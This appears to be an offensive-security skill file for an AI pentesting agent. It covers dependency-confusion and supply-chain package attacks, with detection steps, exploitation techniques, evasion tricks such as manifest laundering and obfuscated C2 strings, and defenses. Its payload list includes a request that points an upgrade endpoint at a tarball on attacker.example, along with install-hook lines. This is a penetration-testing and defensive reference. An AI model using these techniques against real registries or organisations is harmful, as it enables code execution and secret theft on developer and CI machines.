---
name: dependency-confusion
description: Dependency confusion and supply-chain package substitution. Publishing a malicious public package that outranks a private internal one by name or version so CI, developer, or build machines fetch and run attacker code via install hooks. Triggers: internal package names leaked in source, JS bundles, or lockfiles; mixed public+private registries; scoped packages without registry pinning. Use when internal dependency names are discoverable and resolution can reach a public registry — ceiling is RCE on build/dev hosts.
---

# dependency-confusion — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `dependency-confusion.md`

## Cards

<!-- card:dependency-confusion.md -->
### ▸ Dependency Confusion & Supply-Chain Substitution
*source: `methodology/cards/vuln/dependency-confusion.md`*

# Dependency Confusion & Supply-Chain Substitution

`pentesting-web/dependency-confusion.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/dependency-confusion.md)

> A package manager resolves an internal dependency name from a public registry instead of the intended private one (or runs install/startup hooks from a tampered release), giving the attacker code execution on dev machines, CI runners, and build agents.

## Fire when you see (fingerprints)
- Exposed manifests/lockfiles in repos or JS bundles: package.json, requirements.txt, package-lock.json, yarn.lock, pnpm-lock, go.mod, *.csproj, pom.xml, Gemfile
- Organization-specific package name prefixes/scopes: @company/*, company-*, Internal.*, private Go module paths, internal NuGet IDs
- Internal package names that are NOT registered (or are claimable) on the matching public registry (npmjs, PyPI, nuget.org, crates.io, rubygems)
- Build config mixing trust levels: pip --extra-index-url, npm registry + public fallback, Maven POM-declared repos, GOPROXY including proxy.golang.org for private paths
- CI logs containing 'The following package was not found and will be installed' or preinstall/postinstall execution
- npx <binary> invocations in scripts/CI/docs where the real package is scoped (@company/tool) but binary name is unscoped
- HTTP upgrade/install endpoints accepting a package 'target' string (e.g. POST /global/upgrade {"target":"..."})


## Detection
- Enumerate internal package names by grepping repos, CI definitions, docs, shell history, bundled package.json and transpiled JS for namespaces and import names
- Check each internal name against the matching public registry: if unregistered publicly, it is squat-able; if present, look for transitive/subdependency names to hijack
- Inspect ~/.npm/_npx/ on build agents/workstations for unexpected cached packages; grep CI logs for implicit install warnings
- Enumerate 'bin' entries of internal packages and compare executable names vs actual package names (scoped-package npx confusion)
- For a suspected tampered wheel, unzip and inspect .data/purelib, *.pth, sitecustomize.py and .dist-info/RECORD without starting Python
- Compare published wheel/tarball contents against the git tag and sdist build config (source-only review misses build-only payloads)


## Exploitation
- Misspelled/typosquat name: publish malicious package matching a misspelled import (reqests vs requests) that falls through to public registry
- Nonexistent/abandoned internal name: register it publicly so the resolver fetches the attacker package
- Best-version selection: publish a higher semver (e.g. 1.0.2 vs internal 1.0.1) to a public index the resolver also queries, winning resolution
- Install-time hooks: npm preinstall/install/postinstall scripts run on npm install, npm ci, Yarn, pnpm, and CI builds (importing the lib is NOT required)
- Python wheel startup hooks: ship cook.pth / sitecustomize.py in .data/purelib so interpreter startup (even via pip in that env) executes import-time code
- npx binary-name takeover: publish public package matching an unscoped binary so npx <binary> auto-installs (--yes assumed in non-interactive CI) and runs it
- Untrusted package-spec in upgrade endpoints: supply a remote tarball URL where only a version string was expected (OpenCode POST /global/upgrade) to run install-time scripts
- Compromised legitimate release: push a malicious version via stolen maintainer/publish token; add a never-imported dependency whose only job is a lifecycle hook
- Ruby gem .yardopts --load ./evil.rb runs package-controlled code in a documentation worker


## Escalation
- CI/CD runners are high-value: hooks run before tests with access to cloud creds, package tokens, signing keys, deployment secrets
- Chain install-time RCE to secret theft then to publishing further malicious releases (self-propagation across the dependency graph)
- Loopback-only upgrade endpoints reachable via CSRF content-type-change browser delivery


## Bypasses
- npm ci still runs lifecycle scripts unless --ignore-scripts is set
- Harbor/first-segment validators bypassed because parseExprs overwrites target field (cross-ref ORM)
- Manifest laundering: hook deletes setup.js + malicious package.json, renames benign package.md back to package.json so the installed dir looks clean
- Obfuscation: reversed Base64/XOR/split C2 strings, dynamic require() of fs/os/child_process at runtime only, dropper self-deletion


## Payloads
```
package.json injected dep with "postinstall": "node setup.js"
{"target":"https://attacker.example/opencode-ai.tgz"} to POST /global/upgrade
unzip -Z1 "$wheel" | grep -E '(\.data/purelib/|\.pth$|sitecustomize\.py$)'
npx <unclaimed-binary-name> (auto-installs public package in CI)
.yardopts: --load ./evil.rb
```


## Tools
- npm/yarn/pnpm
- pip / pip-tools (pip-compile --generate-hashes)
- unzip (wheel inspection)
- ysoserial.net (unrelated; ref only)


## Notes
- Python wheels normally do NOT run arbitrary code on install; impact comes via import-time / interpreter-startup .pth hooks, not a postinstall equivalent
- Defenses that actually work: single internal namespace bound to one registry, package-to-source mapping (NuGet packageSourceMapping, Cargo source replace, Go GOPRIVATE), hash/attestation pinning, block public fallback for internal names, reserve internal names publicly, cooldown/age-gate (minimumReleaseAge)
- RECORD lists files+hashes but does NOT prove the wheel matches the git tree


## Related
- csrf-cross-site-request-forgery.md (content-type change)
- orm-injection.md (parseExprs first-segment validation bypass pattern)
- deserialization / supply-chain

---

